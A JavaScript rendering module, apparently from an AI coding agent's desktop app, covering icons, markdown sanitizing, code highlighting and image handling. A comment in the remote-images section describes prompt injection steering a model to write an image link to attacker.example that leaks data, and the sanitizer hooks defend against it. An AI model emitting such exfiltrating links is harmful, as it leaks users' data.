'use strict';
/* global cf, marked, DOMPurify, hljs */
// Part of the window's script, split by feature. The files are plain scripts,
// loaded in order by index.html and sharing one global scope: what one
// declares, the later ones use. Icons, small helpers, markdown and the images an answer names in the session folder.

// ── Icons (constant markup only) ───────────────────────────────────────────
const ICON = {
  plus: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M12 5v14M5 12h14"/></svg>',
  folder: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M3 7a2 2 0 0 1 2-2h4l2 2h8a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/></svg>',
  // Group & sort: lines that get shorter, as a list being ordered.
  sort: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"><path d="M4 6h16M7 12h10M10 18h4"/></svg>',
  calendar: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="3.5" y="5" width="17" height="15" rx="2"/><path d="M3.5 10h17M8 3v4M16 3v4"/></svg>',
  list: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"><path d="M9 6h11M9 12h11M9 18h11M4.5 6h.01M4.5 12h.01M4.5 18h.01"/></svg>',
  text: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4 19l5-14 5 14M5.8 14h6.4M15 15.5a2.5 2.5 0 1 0 5 0v-3a2.5 2.5 0 1 0-5 0M20 12.5V19"/></svg>',
  arrowDown: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 5v14M5 12l7 7 7-7"/></svg>',
  arrowUp: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 19V5M5 12l7-7 7 7"/></svg>',
  stop: '<svg viewBox="0 0 24 24" fill="currentColor"><rect x="6.5" y="6.5" width="11" height="11" rx="2"/></svg>',
  check: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><path d="M5 12.5l4.5 4.5L19 7.5"/></svg>',
  x: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round"><path d="M6 6l12 12M18 6L6 18"/></svg>',
  dot: '<svg viewBox="0 0 24 24" fill="currentColor"><circle cx="12" cy="12" r="4.5"/></svg>',
  minus: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round"><path d="M7 12h10"/></svg>',
  chevron: '<svg class="chev" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M9 6l6 6-6 6"/></svg>',
  model: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M12 3l8 4.5v9L12 21l-8-4.5v-9z"/><path d="M12 12l8-4.5M12 12v9M12 12L4 7.5"/></svg>',
  shield: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M12 3l7 3v6c0 4.5-3 7.5-7 9-4-1.5-7-4.5-7-9V6z"/></svg>',
  bolt: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M13 3L5 13h6l-1 8 8-10h-6z"/></svg>',
  caret: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M7 10l5 5 5-5"/></svg>',
  gear: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.7 1.7 0 0 0 .3 1.8l.1.1a2 2 0 1 1-2.8 2.8l-.1-.1a1.7 1.7 0 0 0-1.8-.3 1.7 1.7 0 0 0-1 1.5V21a2 2 0 1 1-4 0v-.1a1.7 1.7 0 0 0-1.1-1.5 1.7 1.7 0 0 0-1.8.3l-.1.1a2 2 0 1 1-2.8-2.8l.1-.1a1.7 1.7 0 0 0 .3-1.8 1.7 1.7 0 0 0-1.5-1H3a2 2 0 1 1 0-4h.1a1.7 1.7 0 0 0 1.5-1.1 1.7 1.7 0 0 0-.3-1.8l-.1-.1a2 2 0 1 1 2.8-2.8l.1.1a1.7 1.7 0 0 0 1.8.3H9a1.7 1.7 0 0 0 1-1.5V3a2 2 0 1 1 4 0v.1a1.7 1.7 0 0 0 1 1.5 1.7 1.7 0 0 0 1.8-.3l.1-.1a2 2 0 1 1 2.8 2.8l-.1.1a1.7 1.7 0 0 0-.3 1.8V9a1.7 1.7 0 0 0 1.5 1H21a2 2 0 1 1 0 4h-.1a1.7 1.7 0 0 0-1.5 1z"/></svg>',
  file: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5"/></svg>',
  gauge: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4.5 16.5a8 8 0 1 1 15 0"/><path d="M12 15l4-5"/></svg>',
  monitor: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="4" width="18" height="12" rx="2"/><path d="M8 20h8M12 16v4"/></svg>',
  crop: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M6 2v14a2 2 0 0 0 2 2h14"/><path d="M2 6h14a2 2 0 0 1 2 2v14"/></svg>',
  image: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><rect x="3" y="4" width="18" height="16" rx="2.5"/><circle cx="9" cy="10" r="1.8"/><path d="M21 16l-5-5-9 9"/></svg>',
  upload: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 16V4M6 10l6-6 6 6M4 20h16"/></svg>',
  robot: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="4" y="8" width="16" height="11" rx="3"/><path d="M12 4v4M9 13h.01M15 13h.01M9.5 16.5h5"/></svg>',
  eye: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M2 12s3.6-7 10-7 10 7 10 7-3.6 7-10 7S2 12 2 12z"/><circle cx="12" cy="12" r="3"/></svg>',
  mic: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="3" width="6" height="11" rx="3"/><path d="M5.5 11a6.5 6.5 0 0 0 13 0M12 17.5V21"/></svg>',
  compress: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M4 14h6v6M20 10h-6V4M14 10l7-7M3 21l7-7"/></svg>',
  wider: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M18 6l-6 6 6 6M12 6l-6 6 6 6"/></svg>',
  narrower: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M6 6l6 6-6 6M12 6l6 6-6 6"/></svg>',
  card: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="5.5" width="18" height="13" rx="2.5"/><path d="M3 10h18M7 15h3"/></svg>',
  key: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="8" cy="15" r="4"/><path d="M10.8 12.2 20 3M17 6l3 3M14.5 8.5l2.5 2.5"/></svg>',
  more: '<svg viewBox="0 0 24 24" fill="currentColor"><circle cx="5" cy="12" r="1.8"/><circle cx="12" cy="12" r="1.8"/><circle cx="19" cy="12" r="1.8"/></svg>',
  edit: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4 20h4L19 9l-4-4L4 16v4z"/><path d="M14 6l4 4"/></svg>',
  copy: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><rect x="8" y="8" width="12" height="12" rx="2"/><path d="M16 8V6a2 2 0 0 0-2-2H6a2 2 0 0 0-2 2v8a2 2 0 0 0 2 2h2"/></svg>',
  pin: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M9 4h6l-1 5 3 3v2H7v-2l3-3-1-5z"/><path d="M12 14v6"/></svg>',
  trash: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M4 7h16M10 11v6M14 11v6M6 7l1 13h10l1-13M9 7V4h6v3"/></svg>',
  user: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"><circle cx="12" cy="8" r="4"/><path d="M4 20c1.5-4 4.5-6 8-6s6.5 2 8 6"/></svg>',
  lock: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><rect x="5" y="10" width="14" height="10" rx="2"/><path d="M8 10V7a4 4 0 0 1 8 0v3"/></svg>',
  phone: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="7" y="2.5" width="10" height="19" rx="2.5"/><path d="M11 18h2"/></svg>',
  sliders: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round"><path d="M4 6h10M18 6h2M4 12h4M12 12h8M4 18h12M20 18h0"/><circle cx="16" cy="6" r="2"/><circle cx="10" cy="12" r="2"/><circle cx="18" cy="18" r="2"/></svg>',
  plug: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M9 3v5M15 3v5M6 8h12v3a6 6 0 0 1-12 0V8zM12 17v4"/></svg>',
  hourglass: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M6 3h12M6 21h12"/><path d="M7.5 3c0 4.5 4.5 5.5 4.5 9s-4.5 4.5-4.5 9M16.5 3c0 4.5-4.5 5.5-4.5 9s4.5 4.5 4.5 9"/></svg>',
  sparkle: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M12 3l1.8 5.2L19 10l-5.2 1.8L12 17l-1.8-5.2L5 10l5.2-1.8z"/></svg>',
  // A container: a cloud sandbox's image.
  box: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><path d="M12 3l8 4.5v9L12 21l-8-4.5v-9z"/><path d="M4 7.5l8 4.5 8-4.5M12 12v9"/></svg>',
  branch: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="6.5" cy="5.5" r="2.4"/><circle cx="6.5" cy="18.5" r="2.4"/><circle cx="17.5" cy="9" r="2.4"/><path d="M6.5 7.9v8.2"/><path d="M17.5 11.4a5 5 0 0 1-5 4.6H9.4"/></svg>',
  refresh: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round"><path d="M20 11a8 8 0 1 0-2.6 6"/><path d="M20 4.5V11h-6"/></svg>',
  search: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round"><circle cx="11" cy="11" r="6.5"/><path d="M16 16l4.5 4.5"/></svg>',
  download: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M12 4v12M6 10l6 6 6-6M4 20h16"/></svg>',
  coins: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><ellipse cx="9" cy="7" rx="5.5" ry="2.5"/><path d="M3.5 7v4c0 1.4 2.5 2.5 5.5 2.5S14.5 12.4 14.5 11V7"/><path d="M9.5 16.4c.9 1.2 3 2.1 5.5 2.1 3 0 5.5-1.1 5.5-2.5v-4c0-1.2-1.9-2.2-4.4-2.4"/></svg>',
  external: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M14 4h6v6M20 4l-9 9"/><path d="M18 14v4a2 2 0 0 1-2 2H6a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2h4"/></svg>',
  terminal: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="4.5" width="18" height="15" rx="2.5"/><path d="M7.5 9.5l3 2.5-3 2.5M12.5 15h4"/></svg>',
  dockBottom: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><rect x="3" y="4" width="18" height="16" rx="2.5"/><path d="M3 14h18"/></svg>',
  sidebar: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><rect x="3" y="4" width="18" height="16" rx="2.5"/><path d="M9.5 4v16"/></svg>',
  globe: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="9"/><path d="M3 12h18M12 3c2.5 2.7 3.8 5.7 3.8 9s-1.3 6.3-3.8 9c-2.5-2.7-3.8-5.7-3.8-9S9.5 5.7 12 3z"/></svg>',
  arrowLeft: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M19 12H5M11 6l-6 6 6 6"/></svg>',
  arrowRight: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M5 12h14M13 6l6 6-6 6"/></svg>',
  chat: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="M20 12.5a7.5 7.5 0 0 1-11 6.6L4 20l1-4.3A7.5 7.5 0 1 1 20 12.5z"/><path d="M9 11.5h6M9 14.5h3.5"/></svg>',
  code: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M8 7l-5 5 5 5M16 7l5 5-5 5"/></svg>',
  dockRight: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linejoin="round"><rect x="3" y="4" width="18" height="16" rx="2.5"/><path d="M14 4v16"/></svg>',
};
const LOGO = '<svg viewBox="0 0 32 32"><defs><linearGradient id="cfg" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="#8b9bff"/><stop offset="1" stop-color="#b48cff"/></linearGradient></defs><rect width="32" height="32" rx="9" fill="url(#cfg)"/><path d="M9.5 11l5 5-5 5M16.5 21h6.5" fill="none" stroke="#0b0d12" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/></svg>';

// ── Helpers ────────────────────────────────────────────────────────────────
const $ = (id) => document.getElementById(id);

function el(tag, className, text) {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text != null) node.textContent = text;
  return node;
}

function icon(name, className = 'icon') {
  const node = el('span', className);
  node.innerHTML = ICON[name];
  return node;
}

function chevron() {
  const holder = el('span');
  holder.innerHTML = ICON.chevron;
  return holder.firstChild;
}

async function call(fn, arg) {
  const res = await fn(arg);
  if (!res || !res.ok) {
    const err = new Error((res && res.error && res.error.message) || 'Something went wrong.');
    Object.assign(err, (res && res.error) || {});
    throw err;
  }
  return res.data;
}

// Formatting lives in lib/format.js, where it is tested.
const {
  fmtNum, baseName, firstLine, lineCount, fmtCompact, fmtTokens, fmtDuration,
  relTime, relAgo, fmtStamp, clipText, runErrorText,
} = CF_FORMAT;
const nowIso = () => new Date().toISOString();

// ── Remote images in an answer ─────────────────────────────────────────────
// An answer is written by a model, and a model can be steered by what it reads:
// a web page or a file can tell it to write ![](https://attacker.example/?d=…),
// and an image that loads by itself would send that data away with nobody
// clicking anything. So an image loads on its own only from CodingFleet (the
// images the agent generates live on files.codingfleet.com) or from the API
// the app talks to; any other one waits behind a button that names its host.
// Removed while sanitizing, before the HTML exists anywhere a browser would
// fetch it: an <img> fetches as soon as its src is set, even detached.
function trustedImageHost(host) {
  const h = String(host || '').toLowerCase();
  if (h === 'codingfleet.com' || h.endsWith('.codingfleet.com')) return true;
  try {
    return Boolean(S.settings && S.settings.apiBase) && h === new URL(S.settings.apiBase).host.toLowerCase();
  } catch {
    return false;
  }
}

function remoteImageHost(src) {
  try {
    const url = new URL(String(src || ''));
    return /^https?:$/.test(url.protocol) ? url.host : null;
  } catch {
    return null; // a relative path: a file in the session folder, handled later
  }
}

// A path that names its drive (C:\out\run.mp4) or a file:// address is a
// file on this computer, which the sanitizer does not know as an address: it
// is kept on a link and a picture. A link is never followed (13-boot.js takes
// the click); a picture's path is moved aside below, so nothing loads it.
DOMPurify.addHook('uponSanitizeAttribute', (node, data) => {
  const wanted = (node.nodeName === 'A' && data.attrName === 'href') || (node.nodeName === 'IMG' && data.attrName === 'src');
  if (wanted && window.CF_FILE_LINKS && CF_FILE_LINKS.isAbsoluteLocal(data.attrValue)) data.forceKeepAttr = true;
});

DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  // The other ways markup names a picture that a page fetches by itself: a
  // srcset, a table's or a cell's background, a video's poster, a style. None
  // is needed in an answer, and each can name any host.
  for (const name of ['srcset', 'background', 'poster', 'style']) {
    if (node.hasAttribute(name)) node.removeAttribute(name);
  }
  const tag = node.nodeName.toLowerCase();
  // An address on anything but a link is fetched at once: an SVG <image>, a
  // filter's <feImage>, a <use>. A link waits for a click (13-boot.js takes
  // it). A reference inside the same drawing (#id) is kept.
  if (tag !== 'a') {
    for (const name of ['href', 'xlink:href']) {
      if (node.hasAttribute(name) && !String(node.getAttribute(name)).trim().startsWith('#')) node.removeAttribute(name);
    }
  }
  if (tag !== 'img' && !(tag === 'input' && node.getAttribute('type') === 'image')) return;
  // //host/a.png and \\host\share\a.png name another computer. From this page,
  // which is a file, that is a network share: the fetch would go out, and on
  // Windows it would offer the user's sign-in to that computer.
  if (/^\s*[\\/]{2}/.test(String(node.getAttribute('src') || ''))) {
    node.removeAttribute('src');
    return;
  }
  if (node.nodeName === 'IMG' && window.CF_FILE_LINKS && CF_FILE_LINKS.isAbsoluteLocal(node.getAttribute('src'))) {
    node.setAttribute('data-local-src', node.getAttribute('src'));
    node.removeAttribute('src');
    return;
  }
  const host = remoteImageHost(node.getAttribute('src'));
  if (host && !trustedImageHost(host)) {
    node.setAttribute('data-remote-src', node.getAttribute('src'));
    node.removeAttribute('src');
  }
});

const md = (text) => DOMPurify.sanitize(marked.parse(text || '', { gfm: true, breaks: false }));

// An image held back for its host: a button that says where it comes from,
// and loads it only when pressed.
function gateRemoteImage(img) {
  const src = img.getAttribute('data-remote-src');
  const host = remoteImageHost(src) || 'another site';
  const gate = el('button', 'remote-image-gate');
  gate.type = 'button';
  gate.title = `${src}\nLoading it tells ${host} that you opened this answer, and anything in the address.`;
  gate.append(icon('image'), el('span', null, `Show image from ${host}`));
  gate.addEventListener('click', () => {
    img.removeAttribute('data-remote-src');
    img.src = src;
    gate.replaceWith(img);
  });
  img.replaceWith(gate);
}

// Natural sizes of images already loaded, so a streamed answer that is drawn
// again keeps each image's box instead of collapsing and jumping. By address,
// the newest last, so many: a picture written into an answer as a data: URL is
// not kept by its whole text.
const imageSizes = new Map();
const IMAGE_SIZES_MAX = 500;
const IMAGE_SIZE_KEY_MAX = 4096;

function rememberImageSize(src, size) {
  if (!src || src.length > IMAGE_SIZE_KEY_MAX) return;
  imageSizes.delete(src);
  imageSizes.set(src, size);
  if (imageSizes.size > IMAGE_SIZES_MAX) imageSizes.delete(imageSizes.keys().next().value);
}

// Code blocks: colors for the language, its name, and a copy button.
const HIGHLIGHT_LIMIT = 200_000;   // longer code is shown plain
const GUESS_LIMIT = 20_000;        // a block without a language is guessed up to this size
const LANGUAGE_NAMES = {
  js: 'JavaScript', javascript: 'JavaScript', jsx: 'JSX', ts: 'TypeScript', typescript: 'TypeScript',
  tsx: 'TSX', py: 'Python', python: 'Python', sh: 'Shell', bash: 'Bash', shell: 'Shell', zsh: 'Shell',
  ps1: 'PowerShell', powershell: 'PowerShell', cs: 'C#', csharp: 'C#', cpp: 'C++', 'c++': 'C++', c: 'C',
  go: 'Go', rs: 'Rust', rust: 'Rust', rb: 'Ruby', ruby: 'Ruby', php: 'PHP', java: 'Java', kt: 'Kotlin',
  kotlin: 'Kotlin', swift: 'Swift', sql: 'SQL', html: 'HTML', xml: 'XML', css: 'CSS', scss: 'SCSS',
  json: 'JSON', yaml: 'YAML', yml: 'YAML', toml: 'TOML', ini: 'INI', md: 'Markdown', markdown: 'Markdown',
  dockerfile: 'Dockerfile', docker: 'Dockerfile', diff: 'Diff', makefile: 'Makefile', lua: 'Lua',
  dart: 'Dart', scala: 'Scala', r: 'R', vue: 'Vue', svelte: 'Svelte', graphql: 'GraphQL', nginx: 'Nginx',
};
// Languages highlight.js knows under another name.
const LANGUAGE_ALIASES = { vue: 'xml', svelte: 'xml', astro: 'xml', env: 'bash', dotenv: 'bash',
  jsonc: 'json', json5: 'json', hcl: 'ini', terraform: 'ini', tf: 'ini', zsh: 'bash', console: 'bash' };

function codeLanguage(code) {
  const match = /(?:^|\s)language-([\w#+.-]+)/.exec(code.className || '');
  return match ? match[1].toLowerCase() : '';
}

// A streamed answer is drawn again many times a second, and the code blocks it
// has finished are the same each time: their colors are worked out once. Kept
// newest last, within a count and a size.
const HIGHLIGHT_CACHE_ENTRIES = 400;
const HIGHLIGHT_CACHE_CHARS = 8_000_000;
const highlightCache = new Map(); // `${language, or ? for a guess}\0${text}` -> { value, language, relevance }
let highlightCacheChars = 0;

function highlighted(language, text, work) {
  const key = `${language}\0${text}`;
  let hit = highlightCache.get(key);
  if (hit) {
    highlightCache.delete(key);
    highlightCache.set(key, hit);
    return hit;
  }
  hit = work();
  highlightCache.set(key, hit);
  highlightCacheChars += key.length + hit.value.length;
  while (highlightCache.size > HIGHLIGHT_CACHE_ENTRIES || highlightCacheChars > HIGHLIGHT_CACHE_CHARS) {
    const [oldKey, old] = highlightCache.entries().next().value;
    highlightCache.delete(oldKey);
    highlightCacheChars -= oldKey.length + old.value.length;
  }
  return hit;
}

const highlightAs = (language, text) => highlighted(language, text,
  () => ({ value: hljs.highlight(text, { language, ignoreIllegals: true }).value }));

// `writing`: the block of code an answer is still writing, { key, guess, provisional }.
// Guessing a language tries every one, which is too slow for every frame: the
// guess made for a shorter copy of the block stands until the block has
// doubled, and `provisional` says the colors were drawn from that older guess.
function highlightCode(code, lang, writing = null) {
  if (typeof hljs === 'undefined') return '';
  const text = code.textContent;
  if (!text || text.length > HIGHLIGHT_LIMIT) return '';
  const name = LANGUAGE_ALIASES[lang] || lang;
  try {
    if (name && hljs.getLanguage(name)) {
      code.innerHTML = highlightAs(name, text).value;
      return name;
    }
    if (!lang && text.length <= GUESS_LIMIT) {
      const before = writing && writing.guess;
      if (before && before.key === writing.key && text.length < before.length * 2) {
        writing.provisional = true;
        if (!before.language || !hljs.getLanguage(before.language)) return '';
        code.innerHTML = highlightAs(before.language, text).value;
        return before.language;
      }
      const guess = highlighted('?', text, () => {
        const found = hljs.highlightAuto(text);
        return { value: found.value, language: found.language, relevance: found.relevance };
      });
      const sure = Boolean(guess.language && guess.relevance >= 5);
      if (writing) writing.guess = { key: writing.key, language: sure ? guess.language : null, length: text.length };
      if (sure) {
        code.innerHTML = guess.value;
        return guess.language;
      }
    }
  } catch { /* shown plain */ }
  return '';
}

function languageLabel(lang, detected) {
  const key = lang || detected;
  if (!key) return 'Code';
  if (LANGUAGE_NAMES[key]) return LANGUAGE_NAMES[key];
  const known = typeof hljs !== 'undefined' && hljs.getLanguage(key);
  return (known && known.name) || key;
}

// `writing` (see highlightCode) goes to the last block of code in `node`: the
// one an answer is still writing, when `node` is the end of that answer.
function decorateCode(node, writing = null) {
  const pres = [...node.querySelectorAll('pre')];
  for (const [index, pre] of pres.entries()) {
    const code = pre.querySelector('code');
    if (!code || pre.parentElement.classList.contains('code-block')) continue;
    const lang = codeLanguage(code);
    const detected = highlightCode(code, lang, index === pres.length - 1 ? writing : null);
    code.classList.add('hljs');
    const block = el('div', 'code-block');
    const head = el('div', 'code-head');
    const copy = el('button', 'code-copy');
    copy.type = 'button';
    copy.title = 'Copy code';
    copy.innerHTML = ICON.copy;
    copy.append(el('span', null, 'Copy'));
    copy.addEventListener('click', async () => {
      const res = await cf.copyText(code.textContent);
      const label = copy.querySelector('span');
      copy.classList.toggle('done', Boolean(res && res.ok));
      label.textContent = res && res.ok ? 'Copied' : 'Could not copy';
      clearTimeout(copy.timer);
      copy.timer = setTimeout(() => {
        copy.classList.remove('done');
        label.textContent = 'Copy';
      }, 1600);
    });
    head.append(el('span', 'code-lang', languageLabel(lang, detected)), copy);
    pre.replaceWith(block);
    block.append(head, pre);
  }
}

function setMarkdown(node, text) {
  node.innerHTML = md(text);
  finishMarkdown(node, new Set());
  // Drawn whole: a streamed frame that follows starts over (streamMarkdown).
  node.mdBlocks = null;
  node.mdRead = null;
  node.mdGuess = null;
  node.mdText = text;
  node.mdFinal = true;
}

// Each block of an answer reads in the direction of its first letter: a
// paragraph in Arabic or Hebrew right to left, a line of English in it left to
// right, and a list, quote or table the way its first words read. Code is
// always left to right, and does not decide its block's way. (Not dir="auto":
// it passes over children with a dir of their own, so a list would find no
// words and read left to right.) The phone app reads it the same way
// (codingfleet-mobile src/lib/direction.ts).
const RTL_LETTERS = '\u0590-\u08FF\uFB1D-\uFDFF\uFE70-\uFEFF';
const LTR_LETTERS = 'A-Za-z\u00C0-\u00D6\u00D8-\u00F6\u00F8-\u02B8\u0370-\u03FF\u0400-\u052F\u0531-\u058F'
  + '\u0900-\u1FFF\u2C00-\u2DFF\u3040-\u9FFF\uA640-\uA6FF\uAC00-\uD7AF\uF900-\uFAFF';
const FIRST_LETTER = new RegExp(`[${RTL_LETTERS}${LTR_LETTERS}]`);
const RTL_LETTER = new RegExp(`[${RTL_LETTERS}]`);
const TEXT_BLOCKS = 'p, li, ul, ol, h1, h2, h3, h4, h5, h6, blockquote, table, th, td, dl, dt, dd';

function textDirection(node) {
  const walker = document.createTreeWalker(node, NodeFilter.SHOW_TEXT);
  for (let text = walker.nextNode(); text; text = walker.nextNode()) {
    if (text.parentElement.closest('code, pre')) continue;
    const first = FIRST_LETTER.exec(text.data);
    if (first) return RTL_LETTER.test(first[0]) ? 'rtl' : 'ltr';
  }
  return 'ltr';
}

function setTextDirection(node) {
  for (const block of node.querySelectorAll(TEXT_BLOCKS)) block.dir = textDirection(block);
  for (const code of node.querySelectorAll('code, pre')) code.dir = 'ltr';
}

// What sanitized markdown still needs once it is in `node`: code blocks, and
// pictures. `seen` holds the pictures shown before `node` in the same answer.
// Returns the pictures `node` adds to them.
function finishMarkdown(node, seen, writing = null) {
  setTextDirection(node);
  decorateCode(node, writing);
  // A generated image is saved with the answer, and the model often shows it
  // again in its reply: each picture is shown once.
  const shown = [];
  for (const img of node.querySelectorAll('img')) {
    // A held-back remote image has no src yet, nor a local one named by its
    // drive: their addresses are kept aside.
    const key = img.getAttribute('data-remote-src') || img.getAttribute('data-local-src') || img.src;
    if (!seen.has(key)) {
      seen.add(key);
      shown.push(key);
      continue;
    }
    const holder = img.closest('a') || img;
    const block = holder.parentElement;
    holder.remove();
    if (block && block !== node && !block.textContent.trim() && !block.querySelector('img')) block.remove();
  }
  // A path instead of a URL is a file in the session's folder: nothing serves
  // it, so the picture is read through the main process.
  for (const img of node.querySelectorAll('img[data-remote-src]')) gateRemoteImage(img);
  for (const img of node.querySelectorAll('img')) adoptLocalImage(img);
  for (const img of node.querySelectorAll('img')) {
    img.decoding = 'async';
    if (img.dataset.local && !img.getAttribute('src')) continue;
    const src = img.getAttribute('src') || '';
    const known = src.length <= IMAGE_SIZE_KEY_MAX ? imageSizes.get(src) : null;
    if (known) {
      img.width = known.width;
      img.height = known.height;
      img.classList.add('ready');
      continue;
    }
    img.addEventListener('load', () => {
      rememberImageSize(img.getAttribute('src') || '', { width: img.naturalWidth, height: img.naturalHeight });
      img.classList.add('ready');
    }, { once: true });
    img.addEventListener('error', () => img.classList.add('ready', 'broken'), { once: true });
  }
  return shown;
}

// ── An answer as it streams ────────────────────────────────────────────────
// A streamed answer is drawn again on every frame, and drawing all of it each
// time costs more the longer it gets. So it is kept as its top-level blocks
